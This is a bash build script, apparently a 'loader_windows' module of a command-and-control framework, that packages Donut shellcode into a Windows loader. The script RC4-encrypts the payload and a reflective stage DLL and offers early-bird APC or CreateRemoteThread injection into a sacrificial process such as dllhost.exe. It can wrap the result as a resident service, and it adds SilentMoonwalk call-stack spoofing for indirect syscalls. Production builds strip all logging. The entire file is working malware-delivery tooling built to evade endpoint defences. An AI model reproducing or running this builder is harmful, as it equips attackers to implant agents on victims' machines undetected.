#!/usr/bin/env bash
# Build a self-unpacking Windows loader from a Donut sRDI shellcode blob.
#
# Runs on the C2 as a local module ("loader_windows"). Requires:
#   * a MinGW-w64 cross compiler matching --arch
#     (Linux: apt install gcc-mingw-w64-x86-64 / gcc-mingw-w64-i686,
#      Windows/msys2: mingw-w64-x86_64-gcc / mingw-w64-i686-gcc)
#   * a native C compiler (cc/gcc/clang) for the small RC4 pack helper
#   * nasm when --smw on (the default) on x64
#
# --inject apc/ct produces two layers: a real loader DLL that is RC4-encrypted
# and embedded in the host, and the host itself. --inject self produces one
# plain executable that decrypts the blob and calls it in-process, with no
# stage DLL, injection, child process, or syscall spoofing. --format picks the
# host container:
#
#   service  one-shot Windows service executable (default)
#   exe      plain console executable (no service code)
#   dll      DLL exporting Run() for in-memory or normal loading
#
# The packed artifacts are embedded with .incbin (stage_data.S), not RCDATA,
# so the DLL form works when mapped in memory. Shared payload sources are
# mirrored into the operator workspace next to this module: rc4 comes from
# ../../c_agent/, ntsys and smw from ../common/.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# ---- parameters (defaults mirror config.json) ----
SHELLCODE=""
OUTPUT=""
PROCESS="dllhost.exe"
PROCESS_ARGS=""
ARCH="x64"
KEY=""
INJECT="apc"
FORMAT="service"
SMW="on"
VERIFY_MS="5000"
DEBUG_FLAG=""
DEBUG_CHILD="0"
CC_OVERRIDE=""

print_usage() {
	cat <<'EOF'
usage: build.sh --shellcode <agent.bin> [options]

options:
  --shellcode <path>   Donut sRDI shellcode .bin to embed (required)
  --output <path>      output file (default: <shellcode dir>/<name>_svc.exe
                       for service, <name>_loader.exe for exe,
                       <name>_loader.dll for dll)
  --format <service|exe|dll>
                       host container to build (default: service)
                         service = resident Windows service (injects once,
                                   reports RUNNING and stays up until stopped)
                         exe     = plain console executable
                         dll     = DLL exporting Run()
  --process <name>     sacrificial process: bare name (System32) or full path
                       (default: dllhost.exe, e.g. svchost.exe)
  --process-args <s>   optional args for the sacrificial process
  --arch <x64|x86>     architecture of blob and loader (default: x64)
  --cc <cmd>           cross compiler command, optionally with arguments
                       (default: zig cc -target x86_64-windows-gnu, or
                       zig cc -target x86-windows-gnu for --arch x86;
                       install zig from https://ziglang.org/download)
  --key <hex>          RC4 key for the shellcode blob as hex; random 16-byte
                       key when omitted
  --inject <apc|ct|self>
                       load method: apc = early-bird QueueUserAPC (default),
                       ct = classic CreateRemoteThread (needs a sacrificial
                       that stays alive), self = minimal in-process runner
                       (requires --format exe; no stage DLL or injection)
  --smw <on|off>       SilentMoonwalk call-stack spoofing for the loader's
                       indirect syscalls (x64 only; default: on)
  --verify-ms <n>      milliseconds to watch the spawned process after
                       injection before declaring success (default: 5000)
  --debug              keep verbose diagnostics in the binaries (default: no;
                       production builds compile all logging out)
  --debug-child        run the sacrificial process as a debuggee so the loader
                       reports its first exception and exit code (implies
                       --debug; lab builds only)
EOF
}

# resolve to an absolute path without requiring the target to exist
abspath() {
	local p="$1"
	case "$p" in
	/* | [A-Za-z]:* | //*)
		printf '%s' "$p"
		;;
	*)
		local d b resolved
		d="$(dirname "$p")"
		b="$(basename "$p")"
		if resolved="$(cd "$d" 2>/dev/null && pwd)"; then
			printf '%s/%s' "$resolved" "$b"
		else
			printf '%s/%s' "$(pwd)" "$p"
		fi
		;;
	esac
}

needs_value() {
	case "$1" in
	--shellcode | --output | --process | --process-args | --process_args | --arch | --cc | --key | --inject | --format | --smw | --verify-ms | --verify_ms)
		return 0
		;;
	esac
	return 1
}

set_opt() {
	local key="$1" val="$2"
	case "$key" in
	--shellcode) SHELLCODE="$val" ;;
	--output) OUTPUT="$val" ;;
	--process) PROCESS="$val" ;;
	--process-args | --process_args) PROCESS_ARGS="$val" ;;
	--arch) ARCH="$val" ;;
	--cc) CC_OVERRIDE="$val" ;;
	--key) KEY="$val" ;;
	--inject) INJECT="$val" ;;
	--format) FORMAT="$val" ;;
	--smw)
		case "$val" in
		on | true | 1 | yes | "") SMW="on" ;;
		off | false | 0 | no) SMW="off" ;;
		*) SMW="$val" ;;
		esac
		;;
	--verify-ms | --verify_ms) VERIFY_MS="$val" ;;
	--debug-child | --debug_child)
		case "$val" in
		false | 0 | no | "") DEBUG_CHILD="0" ;;
		*) DEBUG_CHILD="1" ;;
		esac
		# the debugger path logs via the DEBUG-gated helpers
		[[ "$DEBUG_CHILD" == "1" ]] && DEBUG_FLAG="1"
		;;
	--debug)
		case "$val" in
		true | 1 | yes) DEBUG_FLAG="1" ;;
		false | 0 | no | "") DEBUG_FLAG="" ;;
		*) DEBUG_FLAG="1" ;;
		esac
		;;
	esac
}

# ---- parse args (order independent, tolerant of unknown flags such as the
# ---- universal --token/--user/--ticket injected by the C2 console)
while [[ $# -gt 0 ]]; do
	case "$1" in
	--help | -h)
		print_usage
		exit 0
		;;
	--debug-child | --debug_child)
		if [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			case "$2" in
			false | 0 | no | "") DEBUG_CHILD="0" ;;
			*) DEBUG_CHILD="1" ;;
			esac
			shift 1
		else
			DEBUG_CHILD="1"
		fi
		# the debugger path logs via the DEBUG-gated helpers
		[[ "$DEBUG_CHILD" == "1" ]] && DEBUG_FLAG="1"
		shift 1
		;;
	--debug)
		# boolean-ish flag; may be followed by an explicit value from the C2
		# console (--debug false/true) or appear bare
		if [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			case "$2" in
			true | 1 | yes) DEBUG_FLAG="1" ;;
			false | 0 | no | "") DEBUG_FLAG="" ;;
			*) DEBUG_FLAG="1" ;;
			esac
			shift 1
		else
			DEBUG_FLAG="1"
		fi
		shift 1
		;;
	--*=*)
		set_opt "${1%%=*}" "${1#*=}"
		shift 1
		;;
	--*)
		if needs_value "$1" && [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			set_opt "$1" "$2"
			shift 2
		else
			set_opt "$1" ""
			shift 1
		fi
		;;
	*)
		shift 1
		;;
	esac
done

# zig is the explicit cross compiler: one pinned toolchain across hosts keeps
# the generated loader byte-for-byte consistent (the reflective stage is very
# sensitive to compiler/linker differences, e.g. TLS layout). --cc still
# overrides it, e.g. to use a mingw-w64 gcc.
case "$ARCH" in
x64 | amd64)
	DEFAULT_CC="zig cc -target x86_64-windows-gnu"
	ARCH_SMW_OK=1
	NASM_FORMAT="win64"
	;;
x86 | 386)
	DEFAULT_CC="zig cc -target x86-windows-gnu"
	ARCH_SMW_OK=0
	NASM_FORMAT=""
	;;
*)
	echo "[-] unsupported arch: $ARCH (use x64 or x86)" >&2
	exit 1
	;;
esac

# --cc overrides the default cross compiler. The value may carry arguments
# (e.g. "zig cc -target x86_64-windows-gnu"), so keep it as an array.
if [[ -n "$CC_OVERRIDE" ]]; then
	read -r -a CC_CMD <<<"$CC_OVERRIDE"
else
	read -r -a CC_CMD <<<"$DEFAULT_CC"
fi
CC="${CC_CMD[0]}"

MINIMAL_SELF=0
if [[ "$INJECT" == self ]]; then
	if [[ "$FORMAT" != exe ]]; then
		echo "[-] --inject self is a plain in-process runner; use --format exe" >&2
		exit 1
	fi
	MINIMAL_SELF=1
fi

SMW_FLAG=""
[[ "$MINIMAL_SELF" == 0 && "$SMW" == on && "$ARCH_SMW_OK" == 1 ]] && SMW_FLAG="-DNTSYS_SMW"

HOSTCC=""
for c in cc gcc clang; do
	if command -v "$c" >/dev/null 2>&1; then
		HOSTCC="$c"
		break
	fi
done

# ---- validate ----
if [[ -z "$SHELLCODE" ]]; then
	echo "[-] --shellcode is required" >&2
	print_usage
	exit 1
fi
if [[ ! -f "$SHELLCODE" ]]; then
	echo "[-] shellcode file not found: $SHELLCODE" >&2
	exit 1
fi
if [[ -z "$HOSTCC" ]]; then
	echo "[-] no host C compiler found (need cc/gcc/clang for the RC4 pack helper)" >&2
	exit 1
fi
if ! command -v "$CC" >/dev/null 2>&1; then
	echo "[-] missing cross compiler: $CC" >&2
	echo "    install zig and put it on PATH (https://ziglang.org/download), or" >&2
	echo "    pass --cc to use a mingw-w64 gcc instead" >&2
	exit 1
fi
if [[ -n "$SMW_FLAG" ]] && ! command -v nasm >/dev/null 2>&1; then
	echo "[-] missing nasm (required when --smw on; use --smw off to disable)" >&2
	exit 1
fi
case "$FORMAT" in
service | exe | dll) ;;
*)
	echo "[-] unsupported --format: $FORMAT (use service, exe or dll)" >&2
	exit 1
	;;
esac
if [[ "$SMW" != on && "$SMW" != off ]]; then
	echo "[-] unsupported --smw: $SMW (use on or off)" >&2
	exit 1
fi
case "$INJECT" in
apc | ct | self) ;;
*)
	echo "[-] unsupported --inject: $INJECT (use apc, ct or self)" >&2
	exit 1
	;;
esac
if [[ ! "$VERIFY_MS" =~ ^[0-9]+$ ]]; then
	echo "[-] --verify-ms must be a non-negative integer" >&2
	exit 1
fi

SHELLCODE_ABS="$(abspath "$SHELLCODE")"

# ---- default output name reflects the format ----
if [[ -z "$OUTPUT" ]]; then
	base="$(basename "$SHELLCODE_ABS")"
	case "$base" in
	*.bin) base="${base%.bin}" ;;
	*.*) base="${base%.*}" ;;
	esac
	case "$base" in
	*.exe) base="${base%.exe}" ;;
	esac
	case "$FORMAT" in
	service) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_svc.exe" ;;
	exe) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_loader.exe" ;;
	dll) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_loader.dll" ;;
	esac
fi
OUTPUT_ABS="$(abspath "$OUTPUT")"
mkdir -p "$(dirname "$OUTPUT_ABS")"

if [[ "$FORMAT" == service ]]; then
	STAGE_SERVICE_FLAG=""
else
	STAGE_SERVICE_FLAG="-DSTAGED_LOADER_NO_SERVICE"
fi

echo "[+] staged_loader build:"
if [[ "$MINIMAL_SELF" == 1 ]]; then
	SMW_DESC="n/a (minimal)"
elif [[ -n "$SMW_FLAG" ]]; then
	SMW_DESC="enabled (x64)"
elif [[ "$ARCH_SMW_OK" == 1 ]]; then
	SMW_DESC="disabled"
else
	SMW_DESC="n/a (x86)"
fi
echo "    shellcode: $SHELLCODE_ABS ($(wc -c <"$SHELLCODE_ABS" | tr -d '[:space:]') bytes)"
echo "    arch:      $ARCH"
echo "    format:    $FORMAT"
echo "    process:   $PROCESS${PROCESS_ARGS:+ args: $PROCESS_ARGS}"
echo "    inject:    $INJECT"
echo "    key:       $([[ -n "$KEY" ]] && echo 'provided' || echo 'random (generated)')"
if [[ "$MINIMAL_SELF" == 1 ]]; then
	echo "    stage:     none (plain in-process runner)"
else
	echo "    stage:     packed (RC4 stage DLL + shellcode blob)"
fi
echo "    smw:       $SMW_DESC"
echo "    verify:    ${VERIFY_MS} ms"
echo "    output:    $OUTPUT_ABS"
echo "    logging:   $([[ -n "$DEBUG_FLAG" ]] && echo 'DEBUG (verbose, keep in binary)' || echo 'none (compiled out)')"
[[ "$DEBUG_CHILD" == "1" ]] && echo "    child:     debuggee (report first exception + exit code)"

# ---- build in a scratch dir so no artifacts pollute the module tree ----
BUILDDIR="$(mktemp -d "${TMPDIR:-/tmp}/staged_loader.XXXXXX")"
trap 'rm -rf "$BUILDDIR"' EXIT

cp "$SCRIPT_DIR"/loader.c "$SCRIPT_DIR"/selfload.c "$SCRIPT_DIR"/stager.c "$SCRIPT_DIR"/dllhost.c \
	"$SCRIPT_DIR"/bootstrap.c "$SCRIPT_DIR"/bootstrap.h \
	"$SCRIPT_DIR"/reflect.c "$SCRIPT_DIR"/reflect.h \
	"$SCRIPT_DIR"/stage_abi.h "$SCRIPT_DIR"/stage_data.h \
	"$SCRIPT_DIR"/pack.c "$SCRIPT_DIR"/config.h \
	"$SCRIPT_DIR"/../../c_agent/src/freestanding/rc4.c \
	"$SCRIPT_DIR"/../common/ntsys.c "$SCRIPT_DIR"/../common/ntsys.h \
	"$BUILDDIR"/
# rc4.c includes its header as "util/rc4.h" (the c_agent util/ layout), so
# keep that path here too.
mkdir -p "$BUILDDIR/util"
cp "$SCRIPT_DIR"/../../c_agent/include/util/rc4.h "$BUILDDIR/util/"
if [[ -n "$SMW_FLAG" ]]; then
	mkdir -p "$BUILDDIR/smw"
	cp "$SCRIPT_DIR"/../common/smw/* "$BUILDDIR/smw/"
fi

# ---- bake build config into config.h (escape C wide strings) ----
esc_c() {
	printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g; s/\r/\\r/g; s/\t/\\t/g'
}

if [[ "$PROCESS" == *$'\n'* || "$PROCESS" == *$'\r'* || "$PROCESS_ARGS" == *$'\n'* || "$PROCESS_ARGS" == *$'\r'* ]]; then
	echo "[-] process and process-args must not contain newlines" >&2
	exit 1
fi
{
	printf '/* generated by build.sh */\n'
	printf '#ifndef STAGED_LOADER_CONFIG_H\n'
	printf '#define STAGED_LOADER_CONFIG_H\n'
	if [[ "$MINIMAL_SELF" == 1 ]]; then
		printf '#define SELF_LOAD 1\n'
		printf '#define STAGED_LOADER_MINIMAL 1\n'
		printf '#define STAGED_LOADER_NO_SERVICE 1\n'
	else
		printf '#define SACRIFICIAL_PROCESS L"%s"\n' "$(esc_c "$PROCESS")"
		printf '#define SACRIFICIAL_ARGS L"%s"\n' "$(esc_c "$PROCESS_ARGS")"
		printf '#define INJECT_VERIFY_MS %s\n' "$VERIFY_MS"
		printf '#define INJECT_DEBUG_CHILD %s\n' "$DEBUG_CHILD"
	fi
	printf '#endif /* STAGED_LOADER_CONFIG_H */\n'
} >"$BUILDDIR/config.h"

# Native MinGW gcc needs a Windows temp path when invoked from MSYS/Cygwin;
# otherwise it falls back to C:\Windows and fails to create temporary files.
# TMPDIR stays a POSIX path for mktemp; TMP/TEMP are what gcc reads.
if command -v cygpath >/dev/null 2>&1; then
	TMP_WIN="$(cygpath -w "${TMPDIR:-${TMP:-/tmp}}")"
	export TMP="$TMP_WIN" TEMP="$TMP_WIN"
fi

cd "$BUILDDIR"

# ---- RC4-encrypt the blob + write key.bin (host-native helper) ----
# MinGW's gcc driver appends .exe to extension-less -o names, so pick the
# actual binary name instead of assuming ./pack.
PACK_OUT="pack"
"$HOSTCC" -O2 -Wall -o "$PACK_OUT" pack.c rc4.c
if [[ ! -x "$PACK_OUT" && -x "pack.exe" ]]; then
	PACK_OUT="pack.exe"
fi
if [[ -n "$KEY" ]]; then
	./"$PACK_OUT" "$SHELLCODE_ABS" payload.bin key.bin "$KEY"
else
	./"$PACK_OUT" "$SHELLCODE_ABS" payload.bin key.bin
fi

# ---- minimal self loader: one EXE, one encrypted blob, no stage ----
# Selected with --inject self --format exe. It deliberately omits the stage
# DLL, reflective mapping, injection, child process, and call-stack spoofing.
if [[ "$MINIMAL_SELF" == 1 ]]; then
	{
		printf '/* build %s */\n' "$BUILDDIR"
		cat <<'EOF'
#if defined(__i386__)
#define SYM(x) _##x
#else
#define SYM(x) x
#endif
.section .rdata,"dr"
.global SYM(staged_loader_payload_start)
SYM(staged_loader_payload_start):
.incbin "payload.bin"
.global SYM(staged_loader_payload_end)
SYM(staged_loader_payload_end):
.global SYM(staged_loader_key_start)
SYM(staged_loader_key_start):
.incbin "key.bin"
.global SYM(staged_loader_key_end)
SYM(staged_loader_key_end):
EOF
	} >stage_data.S

	"${CC_CMD[@]}" -c stage_data.S -o stage_data.o
	"${CC_CMD[@]}" -O2 -Wall -Wextra -DUNICODE -D_UNICODE \
		-DWINVER=0x0601 -D_WIN32_WINNT=0x0601 -I. -c selfload.c -o selfload.o
	"${CC_CMD[@]}" -O2 -Wall -Wextra -c rc4.c -o rc4.o
	"${CC_CMD[@]}" -O2 -s -Wl,--nxcompat -o loader_out.exe \
		selfload.o rc4.o stage_data.o

	if [[ ! -s loader_out.exe ]]; then
		echo "[-] link produced an empty output" >&2
		exit 1
	fi
	magic="$(head -c 2 loader_out.exe | od -An -tx1 | tr -d ' \n')"
	if [[ "$magic" != "4d5a" ]]; then
		echo "[-] output is not a PE ($magic)" >&2
		exit 1
	fi

	cp loader_out.exe "$OUTPUT_ABS"
	SIZE="$(wc -c <"$OUTPUT_ABS" | tr -d '[:space:]')"
	echo "[+] generated payload: $OUTPUT_ABS ($SIZE bytes)"
	if command -v sha256sum >/dev/null 2>&1; then
		echo "    sha256: $(sha256sum "$OUTPUT_ABS" | awk '{print $1}')"
	elif command -v shasum >/dev/null 2>&1; then
		echo "    sha256: $(shasum -a 256 "$OUTPUT_ABS" | awk '{print $1}')"
	fi
	exit 0
fi

INJECT_FLAG=""
[[ "$INJECT" == ct ]] && INJECT_FLAG="-DCLASSIC_INJECT"

# ---- build the stage DLL (the real loader, mapped only in memory) ----
"${CC_CMD[@]}" -O2 -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} $INJECT_FLAG $STAGE_SERVICE_FLAG \
	-DUNICODE -D_UNICODE -DWINVER=0x0601 -D_WIN32_WINNT=0x0601 $SMW_FLAG \
	-I. -c loader.c -o loader_stage.o
"${CC_CMD[@]}" -O2 -Wall -Wextra $SMW_FLAG -I. -c ntsys.c -o ntsys.o
"${CC_CMD[@]}" -O2 -Wall -Wextra -c rc4.c -o rc4.o
STAGE_OBJS="loader_stage.o rc4.o ntsys.o"
if [[ -n "$SMW_FLAG" ]]; then
	"${CC_CMD[@]}" -O2 -Wall -Wextra -I. -c smw/SilentMoonwalk.c -o smw/SilentMoonwalk.o
	nasm -f "$NASM_FORMAT" smw/DesyncSpoofer.asm -o smw/DesyncSpoofer.o
	STAGE_OBJS="$STAGE_OBJS smw/SilentMoonwalk.o smw/DesyncSpoofer.o"
fi
# --dynamicbase keeps the base relocation table; the reflective loader needs
# it to map the DLL away from its preferred base.
"${CC_CMD[@]}" -O2 -s -shared -Wl,--dynamicbase -Wl,--nxcompat -o stage.dll \
	$STAGE_OBJS -ladvapi32 -lshell32

if [[ ! -s stage.dll ]]; then
	echo "[-] stage DLL link produced an empty output" >&2
	exit 1
fi
if [[ "$(head -c 2 stage.dll | od -An -tx1 | tr -d ' \n')" != "4d5a" ]]; then
	echo "[-] stage DLL is not a PE" >&2
	exit 1
fi

# ---- RC4-encrypt the stage DLL (fresh random key per build) ----
./"$PACK_OUT" stage.dll stage.bin stage_key.bin

# ---- embed the packed artifacts as a data section (.incbin) ----
# The C side refers to the plain C names, but 32-bit PE/COFF decorates C
# symbols with a leading underscore. GCC preprocesses this .S, so pick the
# right spelling per target; otherwise the i686 host link fails with
# "undefined reference to staged_loader_stage_start".
# Zig's global cache is keyed on the source text, not on the .incbin inputs,
# so a byte-identical stage_data.S would make it silently reuse a previous
# build's stage_data.o (old stage/payload/key). Emit a per-build unique
# comment to force a cache miss while everything else still hits the cache.
{
	printf '/* build %s */\n' "$BUILDDIR"
	cat <<'EOF'
#if defined(__i386__)
#define SYM(x) _##x
#else
#define SYM(x) x
#endif
.section .rdata,"dr"
.global SYM(staged_loader_stage_start)
SYM(staged_loader_stage_start):
.incbin "stage.bin"
.global SYM(staged_loader_stage_end)
SYM(staged_loader_stage_end):
.global SYM(staged_loader_stage_key_start)
SYM(staged_loader_stage_key_start):
.incbin "stage_key.bin"
.global SYM(staged_loader_stage_key_end)
SYM(staged_loader_stage_key_end):
.global SYM(staged_loader_payload_start)
SYM(staged_loader_payload_start):
.incbin "payload.bin"
.global SYM(staged_loader_payload_end)
SYM(staged_loader_payload_end):
.global SYM(staged_loader_key_start)
SYM(staged_loader_key_start):
.incbin "key.bin"
.global SYM(staged_loader_key_end)
SYM(staged_loader_key_end):
EOF
} >stage_data.S
"${CC_CMD[@]}" -c stage_data.S -o stage_data.o

# ---- build the host container ----
"${CC_CMD[@]}" -O2 -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} -c bootstrap.c -o bootstrap.o
"${CC_CMD[@]}" -O2 -Wall -Wextra -c reflect.c -o reflect.o
"${CC_CMD[@]}" -O2 -Wall -Wextra -c rc4.c -o rc4_host.o

HOST_OBJS="bootstrap.o reflect.o rc4_host.o stage_data.o"
if [[ "$FORMAT" == dll ]]; then
	"${CC_CMD[@]}" -O2 -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} -c dllhost.c -o host.o
	# --dynamicbase lets the DLL relocate when mapped in memory.
	"${CC_CMD[@]}" -O2 -s -shared -Wl,--dynamicbase -Wl,--nxcompat -o loader_out.dll \
		host.o $HOST_OBJS -lshell32
	BUILT="loader_out.dll"
else
	"${CC_CMD[@]}" -O2 -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} -DUNICODE -D_UNICODE \
		-DWINVER=0x0601 -D_WIN32_WINNT=0x0601 -c stager.c -o host.o
	"${CC_CMD[@]}" -O2 -s -o loader_out.exe host.o $HOST_OBJS -lshell32
	BUILT="loader_out.exe"
fi

# ---- sanity check the PE before copying it out ----
if [[ ! -s "$BUILT" ]]; then
	echo "[-] link produced an empty output" >&2
	exit 1
fi
magic="$(head -c 2 "$BUILT" | od -An -tx1 | tr -d ' \n')"
if [[ "$magic" != "4d5a" ]]; then
	echo "[-] output is not a PE ($magic)" >&2
	exit 1
fi

cp "$BUILT" "$OUTPUT_ABS"
SIZE="$(wc -c <"$OUTPUT_ABS" | tr -d '[:space:]')"
echo "[+] generated payload: $OUTPUT_ABS ($SIZE bytes)"
if command -v sha256sum >/dev/null 2>&1; then
	echo "    sha256: $(sha256sum "$OUTPUT_ABS" | awk '{print $1}')"
elif command -v shasum >/dev/null 2>&1; then
	echo "    sha256: $(shasum -a 256 "$OUTPUT_ABS" | awk '{print $1}')"
fi
